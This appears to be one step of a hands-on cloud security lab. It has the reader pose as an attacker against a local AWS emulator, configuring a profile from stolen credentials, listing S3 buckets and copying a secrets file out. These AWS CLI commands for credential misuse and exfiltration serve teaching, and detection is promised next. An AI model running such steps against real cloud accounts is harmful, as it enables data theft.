# Phase 2: The First Cloud Attack (Data Exfiltration)

Now that you have "stolen" the credentials for `dev-analyst`, we are going to switch roles. You are now the **Attacker**.

## 1. Setup the Attacker Profile
We will simulate an attacker's machine by creating a new AWS profile named `attacker`.

Run this in WSL (Replace `<ACCESS_KEY>` and `<SECRET_KEY>` with the ones you got from Phase 1):
```bash
aws configure set aws_access_key_id YOUR_ACCESS_KEY --profile attacker
aws configure set aws_secret_access_key YOUR_SECRET_KEY --profile attacker
aws configure set region us-east-1 --profile attacker
```

## 2. Reconnaissance (Who am I?)
The first thing an attacker does is check who they are and what account they are in.
```bash
aws sts get-caller-identity --profile attacker --endpoint-url http://localhost:4566
```

## 3. Discovery (What can I see?)
Now, check for S3 buckets.
```bash
aws s3 ls --profile attacker --endpoint-url http://localhost:4566
```

## 4. Exfiltration (Steal the Data)
Download the secret file from the bucket you found.
```bash
# Example (replace with your actual bucket name)
aws s3 cp s3://company-secrets-12345/secrets.txt stolen_secrets.txt --profile attacker --endpoint-url http://localhost:4566
```

---

## The Mental Model: Discovery & Exfiltration
In a real attack, these actions would happen in seconds. 
- **Discovery**: Listing resources.
- **Exfiltration**: Moving data out of the cloud environment.

**Once you have successfully downloaded `stolen_secrets.txt`, let me know, and we will talk about how to Detect this.**
